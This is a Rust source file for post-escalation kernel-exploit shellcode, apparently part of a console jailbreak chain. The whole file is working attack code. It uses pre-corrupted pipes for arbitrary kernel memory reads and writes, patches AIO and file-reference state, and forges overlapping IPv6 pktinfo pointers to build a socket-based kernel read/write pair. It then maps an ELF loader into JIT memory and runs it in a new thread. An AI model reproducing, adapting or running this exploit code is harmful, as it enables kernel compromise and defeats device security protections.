//! Post-escalation shellcode: pipe R/W, no sysctl.
//!
//! Receives already-crossed pipes from ROP stages. Uses pipe-based kernel
//! R/W for all kernel access. Sysctl OIDs are restored before this
//! shellcode runs.
//!
//! Args layout (byte offsets from args pointer):
//!   +0x00: fn_read             +0x08: fn_write
//!   +0x10: fn_pipe2            +0x18: fn_aio_cancel
//!   +0x20: fn_close            +0x28: fn_memcpy
//!   +0x30: fn_socket           +0x38: fn_setsockopt
//!   +0x40: fn_jitshm_create    +0x48: fn_mmap
//!   +0x50: fn_pthread_create   +0x58: fn_pthread_join
//!   +0x60: fn_dlsym (void*)    +0x68: kernel_data_base
//!   +0x70: master_rd (i32)     +0x74: master_wr (i32)
//!   +0x78: victim_rd (i32)     +0x7C: victim_wr (i32)
//!   +0x80: fd_ptr (u64)        +0x88: fproc (u64)
//!   +0x90: aio_off (u32)       +0x94: w_off (u32)
//!   +0x98: elfldr_staging (u64) +0xA0: elfldr_size (u32)
//!   +0xA8: fn_ioctl            +0xB0: nids (u32)   +0xB4: nfds (u32)
//!   +0xB8: data[] — cleanup_ids[nids], cleanup_fds[nfds], then output
//!
//! Output (at end of data[]):
//!   +0x00: zeroed (i32)      +0x04: aio_cancel_rv (i32)
//!   +0x08: fds_closed (i32)  +0x0C: elfldr_rv (i32)
//!   +0x10: status (i32)      +0x14: thread_handle_lo (i32)
//!   +0x18: diag_pktinfo_readback (u64)
//!   +0x20: diag_pktinfo_expected (u64)

use core::ptr;

type ReadFn = unsafe extern "C" fn(i32, *mut u8, u64) -> i64;
type WriteFn = unsafe extern "C" fn(i32, *const u8, u64) -> i64;
type Pipe2Fn = unsafe extern "C" fn(*mut i32, i32) -> i32;
type CloseFn = unsafe extern "C" fn(i32) -> i32;
type AioCancelFn = unsafe extern "C" fn(*mut u32, i32, *mut u32) -> i32;
type MemcpyFn = unsafe extern "C" fn(*mut u8, *const u8, u64) -> *mut u8;
type SocketFn = unsafe extern "C" fn(i32, i32, i32) -> i32;
type SetsockoptFn = unsafe extern "C" fn(i32, i32, i32, *const u8, i32) -> i32;
type JitshmFn = unsafe extern "C" fn(*const u8, u64, i32) -> i32;
type MmapFn = unsafe extern "C" fn(*mut u8, u64, i32, i32, i32, u64) -> *mut u8;
type PthreadCreateFn = unsafe extern "C" fn(*mut u64, *mut u8, *mut u8, *mut u8, *const u8) -> i32;
type PthreadJoinFn = unsafe extern "C" fn(u64, *mut *mut u8) -> i32;

const FDS: u64 = 0x30;
const PAGE_SIZE: u64 = 0x4000;

const AF_INET6: i32 = 28;
const SOCK_DGRAM: i32 = 2;
const IPPROTO_IPV6: i32 = 41;
const IPV6_2292PKTOPTIONS: i32 = 25;
const IPV6_PKTINFO: i32 = 46;
const IPV6_TCLASS: i32 = 61;

#[repr(C)]
struct ElfldrArgs {
    dlsym: *mut u8,
    rwpipe: *mut i32,
    rwpair: *mut i32,
    pipe_f_data: u64,
    kernel_data_base: u64,
    payloadout: *mut i32,
}

// ELF64 structure byte offsets
mod elf {
    pub const EH_ENTRY: usize = 0x18;
    pub const EH_PHOFF: usize = 0x20;
    pub const EH_SHOFF: usize = 0x28;
    pub const EH_PHNUM: usize = 0x38;
    pub const EH_SHNUM: usize = 0x3C;

    pub const PH_SIZE: usize = 56;
    pub const PH_TYPE: usize = 0x00;
    pub const PH_OFFSET: usize = 0x08;
    pub const PH_VADDR: usize = 0x10;
    pub const PH_FILESZ: usize = 0x20;
    pub const PH_MEMSZ: usize = 0x28;

    pub const SH_SIZE_STRIDE: usize = 64;
    pub const SH_TYPE: usize = 0x04;
    pub const SH_OFFSET: usize = 0x18;
    pub const SH_SIZE: usize = 0x20;

    pub const RE_SIZE: usize = 24;
    pub const RE_OFFSET: usize = 0x00;
    pub const RE_INFO: usize = 0x08;
    pub const RE_ADDEND: usize = 0x10;
}

unsafe fn rd<T: Copy>(base: *const u8, off: usize) -> T {
    ptr::read_unaligned(base.add(off) as *const T)
}

unsafe fn wr<T>(base: *mut u8, off: usize, val: T) {
    ptr::write_unaligned(base.add(off) as *mut T, val);
}

// ── Pipe-based kernel R/W ──

#[repr(C)]
struct PipeBuf {
    cnt: u32,
    r#in: u32,
    out: u32,
    size: u32,
    buffer: u64,
}

struct PipeRw {
    rfn: ReadFn,
    wfn: WriteFn,
    mrd: i32,
    mwr: i32,
    vrd: i32,
    vwr: i32,
}

impl PipeRw {
    unsafe fn flush(&self, c: *mut PipeBuf) -> bool {
        if (self.wfn)(self.mwr, c as *const u8, 24) != 24 {
            return false;
        }
        if (self.rfn)(self.mrd, c as *mut u8, 24) != 24 {
            return false;
        }
        true
    }

    unsafe fn kr64(&self, addr: u64) -> u64 {
        let mut c = PipeBuf { cnt: 8, r#in: 0, out: 0, size: PAGE_SIZE as u32, buffer: addr };
        let mut val: u64 = 0;
        if !self.flush(&mut c) { return 0; }
        (self.rfn)(self.vrd, &mut val as *mut u64 as *mut u8, 8);
        val
    }

    unsafe fn kr32(&self, addr: u64) -> u32 {
        let mut c = PipeBuf { cnt: 4, r#in: 0, out: 0, size: PAGE_SIZE as u32, buffer: addr };
        let mut val: u32 = 0;
        if !self.flush(&mut c) { return 0; }
        (self.rfn)(self.vrd, &mut val as *mut u32 as *mut u8, 4);
        val
    }

    unsafe fn kw32(&self, addr: u64, val: u32) {
        let mut c = PipeBuf { cnt: 4, r#in: 0, out: 0, size: PAGE_SIZE as u32, buffer: addr };
        if !self.flush(&mut c) { return; }
        let mut v = val;
        (self.wfn)(self.vwr, &mut v as *mut u32 as *const u8, 4);
    }
}

// ── ELF loader ──

unsafe fn load_elfldr_elf(
    elf_ptr: *mut u8,
    _elf_size: u32,
    jitshm_create: JitshmFn,
    mmap_fn: MmapFn,
    mcpy: MemcpyFn,
    out_entry: *mut u64,
) -> u64 {
    let e = elf_ptr as *const u8;
    let phoff: u64 = rd(e, elf::EH_PHOFF);
    let shoff: u64 = rd(e, elf::EH_SHOFF);
    let phnum: u16 = rd(e, elf::EH_PHNUM);
    let shnum: u16 = rd(e, elf::EH_SHNUM);
    let entry: u64 = rd(e, elf::EH_ENTRY);

    let mut min_va: u64 = u64::MAX;
    let mut max_va: u64 = 0;
    for i in 0..phnum as usize {
        let p = e.add(phoff as usize + i * elf::PH_SIZE);
        let ptype: u32 = rd(p, elf::PH_TYPE);
        if ptype != 1 { continue; }
        let vaddr: u64 = rd(p, elf::PH_VADDR);
        let memsz: u64 = rd(p, elf::PH_MEMSZ);
        if vaddr < min_va { min_va = vaddr; }
        let end = vaddr + memsz;
        if end > max_va { max_va = end; }
    }
    min_va &= !(PAGE_SIZE - 1);
    max_va = (max_va + PAGE_SIZE - 1) & !(PAGE_SIZE - 1);
    let total = max_va - min_va;

    let empty: u8 = 0;
    let jit_fd = jitshm_create(&empty, total, 7);
    if jit_fd < 0 { return 0; }
    let jit_base = mmap_fn(ptr::null_mut(), total, 7, 1, jit_fd, 0) as u64;
    if jit_base == 0 || jit_base == u64::MAX { return 0; }

    for i in 0..phnum as usize {
        let p = e.add(phoff as usize + i * elf::PH_SIZE);
        let ptype: u32 = rd(p, elf::PH_TYPE);
        let filesz: u64 = rd(p, elf::PH_FILESZ);
        if ptype != 1 || filesz == 0 { continue; }
        let vaddr: u64 = rd(p, elf::PH_VADDR);
        let offset: u64 = rd(p, elf::PH_OFFSET);
        mcpy(
            (jit_base + vaddr - min_va) as *mut u8,
            elf_ptr.add(offset as usize),
            filesz,
        );
    }

    for i in 0..shnum as usize {
        let s = e.add(shoff as usize + i * elf::SH_SIZE_STRIDE);
        let stype: u32 = rd(s, elf::SH_TYPE);
        if stype != 4 { continue; }
        let s_offset: u64 = rd(s, elf::SH_OFFSET);
        let s_size: u64 = rd(s, elf::SH_SIZE);
        let cnt = s_size / elf::RE_SIZE as u64;
        for j in 0..cnt as usize {
            let r = e.add(s_offset as usize + j * elf::RE_SIZE);
            let r_info: u64 = rd(r, elf::RE_INFO);
            let r_offset: u64 = rd(r, elf::RE_OFFSET);
            let r_addend: i64 = rd(r, elf::RE_ADDEND);
            if (r_info & 0xFFFFFFFF) == 8 {
                let dst = (jit_base + r_offset - min_va) as *mut u64;
                ptr::write_unaligned(dst, jit_base.wrapping_add(r_addend as u64) - min_va);
            }
        }
    }

    *out_entry = jit_base + entry - min_va;
    jit_base
}

// ── Main entry ──

/// # Safety
/// `args` must point to a valid mega3 argument block laid out by the orchestrator.
#[no_mangle]
pub unsafe extern "C" fn mega3(args: *mut u8) -> i32 {
    let a = args;

    let rfn: ReadFn = rd(a, 0x00);
    let wfn: WriteFn = rd(a, 0x08);
    let p2: Pipe2Fn = rd(a, 0x10);
    let ac: AioCancelFn = rd(a, 0x18);
    let cl: CloseFn = rd(a, 0x20);
    let mrd: i32 = rd(a, 0x70);
    let mwr: i32 = rd(a, 0x74);
    let vrd: i32 = rd(a, 0x78);
    let vwr: i32 = rd(a, 0x7C);
    let fproc: u64 = rd(a, 0x88);
    let aio_off: u32 = rd(a, 0x90);
    let w_off: u32 = rd(a, 0x94);
    let nids: u32 = rd(a, 0xB0);
    let nfds: u32 = rd(a, 0xB4);
    let ids = a.add(0xB8) as *mut u32;
    let fds_arr = ids.add(nids as usize);
    let out = fds_arr.add(nfds as usize) as *mut u8;

    let rw = PipeRw { rfn, wfn, mrd, mwr, vrd, vwr };

    wr::<i32>(out, 0x10, -1);

    // ── AIO waiter cleanup (pipe R/W) ──
    let at = rw.kr64(fproc + aio_off as u64);
    let mut zeroed: i32 = 0;
    for i in 0..nids {
        let aid = *ids.add(i as usize);
        let bk = rw.kr64(at + ((aid % 0x2000) / 0x80) as u64 * 8);
        if bk == 0 { continue; }
        let en = rw.kr64(bk + (aid % 0x80) as u64 * 0x30 + 0x10);
        if en == 0 { continue; }
        let ba = rw.kr64(en + 0x10);
        if ba == 0 { continue; }
        let w = rw.kr64(ba + w_off as u64);
        if w != 0 {
            rw.kw32(ba + w_off as u64, 0);
            rw.kw32(ba + w_off as u64 + 4, 0);
            zeroed += 1;
        }
    }
    wr::<i32>(out, 0x00, zeroed);
    wr::<i32>(out, 0x04, ac(ids, nids as i32, ids));
    let mut closed: i32 = 0;
    for i in 0..nfds {
        cl(*fds_arr.add(i as usize) as i32);
        closed += 1;
    }
    wr::<i32>(out, 0x08, closed);

    // ── IPv6 socket R/W pair for elfldr ──
    let lk_socket: SocketFn = rd(a, 0x30);
    let lk_setsockopt: SetsockoptFn = rd(a, 0x38);
    let mut rwpair = [0i32; 2];
    let mut rwpipe = [0i32; 2];

    rwpair[0] = lk_socket(AF_INET6, SOCK_DGRAM, 0);
    if rwpair[0] < 0 {
        wr::<i32>(out, 0x10, -20);
        return -20;
    }

    let mut cmsg = [0u8; 24];
    ptr::write_volatile(&mut cmsg[0], 20);
    ptr::write_volatile(&mut cmsg[4], IPPROTO_IPV6 as u8);
    ptr::write_volatile(&mut cmsg[8], IPV6_TCLASS as u8);
    let cmsg_p = core::ptr::addr_of!(cmsg) as *const u8;
    let sr = lk_setsockopt(rwpair[0], IPPROTO_IPV6, IPV6_2292PKTOPTIONS, cmsg_p, 24);
    if sr != 0 {
        wr::<i32>(out, 0x0C, sr);
        wr::<i32>(out, 0x10, -22);
        return -22;
    }

    rwpair[1] = lk_socket(AF_INET6, SOCK_DGRAM, 0);
    if rwpair[1] < 0 {
        wr::<i32>(out, 0x10, -21);
        return -21;
    }

    let pktinfo = [0u8; 20];
    let pktinfo_p = core::ptr::addr_of!(pktinfo) as *const u8;
    let sr = lk_setsockopt(rwpair[1], IPPROTO_IPV6, IPV6_PKTINFO, pktinfo_p, 20);
    if sr != 0 {
        wr::<i32>(out, 0x0C, sr);
        wr::<i32>(out, 0x10, -23);
        return -23;
    }

    if p2(rwpipe.as_mut_ptr(), 0) != 0 {
        wr::<i32>(out, 0x10, -24);
        return -24;
    }

    // Re-derive ofiles from fd_ptr via pipe R/W (fd table may have
    // been reallocated after the AIO fd close above)
    let fd_ptr: u64 = rd(a, 0x80);
    let fdt = rw.kr64(fd_ptr);
    let ofiles = fdt + 8;

    // ── fhold rwpair sockets (pipe R/W) ──
    for &fd in &rwpair {
        let fp = rw.kr64(ofiles + fd as u64 * FDS);
        let cnt = rw.kr32(fp + 0x28);
        rw.kw32(fp + 0x28, cnt + 1);
    }

    // ── Overlap pktinfo pointers (pipe R/W) ──
    let mut master_opts: u64 = 0;
    let mut victim_opts: u64 = 0;
    for (idx, &fd) in rwpair.iter().enumerate() {
        let fp = rw.kr64(ofiles + fd as u64 * FDS);
        let so = rw.kr64(fp);
        let pcb = rw.kr64(so + 0x18);
        let opts = rw.kr64(pcb + 0x120);
        if idx == 0 { master_opts = opts; } else { victim_opts = opts; }
    }
    rw.kw32(master_opts + 0x10, (victim_opts + 0x10) as u32);
    rw.kw32(master_opts + 0x14, ((victim_opts + 0x10) >> 32) as u32);
    rw.kw32(master_opts + 0xC0, 0x13370000);

    // Verify pktinfo overlap
    let check_pkt = rw.kr64(master_opts + 0x10);
    let check_magic = rw.kr32(master_opts + 0xC0);
    wr::<u64>(out, 0x18, check_pkt);
    wr::<u64>(out, 0x20, victim_opts + 0x10);
    if check_pkt != victim_opts + 0x10 {
        wr::<i32>(out, 0x10, -50);
        return -50;
    }
    if check_magic != 0x13370000 {
        wr::<i32>(out, 0x10, -51);
        return -51;
    }

    let rpipe_fp = rw.kr64(ofiles + rwpipe[0] as u64 * FDS);
    let rpipe_f_data = rw.kr64(rpipe_fp);

    // ── JIT + load elfldr ELF ──
    let mcpy: MemcpyFn = rd(a, 0x28);
    let jitshm_create: JitshmFn = rd(a, 0x40);
    let mmap_fn: MmapFn = rd(a, 0x48);
    let elfldr_staging: *mut u8 = rd::<u64>(a, 0x98) as *mut u8;
    let elfldr_size: u32 = rd(a, 0xA0);

    let mut entry_addr: u64 = 0;
    if load_elfldr_elf(elfldr_staging, elfldr_size, jitshm_create, mmap_fn, mcpy, &mut entry_addr) == 0 {
        wr::<i32>(out, 0x10, -10);
        return -10;
    }

    // ── Spawn elfldr + join ──
    let pt_create: PthreadCreateFn = rd(a, 0x50);
    let pt_join: PthreadJoinFn = rd(a, 0x58);
    let fn_dlsym: *mut u8 = rd::<u64>(a, 0x60) as *mut u8;
    let kernel_data_base: u64 = rd(a, 0x68);

    let mut payloadout: i32 = 0;
    let mut elfldr_args = ElfldrArgs {
        dlsym: fn_dlsym,
        rwpipe: rwpipe.as_mut_ptr(),
        rwpair: rwpair.as_mut_ptr(),
        pipe_f_data: rpipe_f_data,
        kernel_data_base,
        payloadout: &mut payloadout,
    };
    let mut thread_handle: u64 = 0;
    let pcr = pt_create(
        &mut thread_handle,
        ptr::null_mut(),
        entry_addr as *mut u8,
        &mut elfldr_args as *mut ElfldrArgs as *mut u8,
        ptr::null(),
    );
    if pcr != 0 {
        wr::<i32>(out, 0x0C, pcr);
        wr::<i32>(out, 0x10, -30);
        return -30;
    }

    let mut thread_rv: *mut u8 = ptr::null_mut();
    pt_join(thread_handle, &mut thread_rv);
    wr::<i32>(out, 0x0C, thread_rv as i32);
    wr::<i32>(out, 0x14, (thread_handle & 0xFFFFFFFF) as i32);

    wr::<i32>(out, 0x10, 0);
    0
}
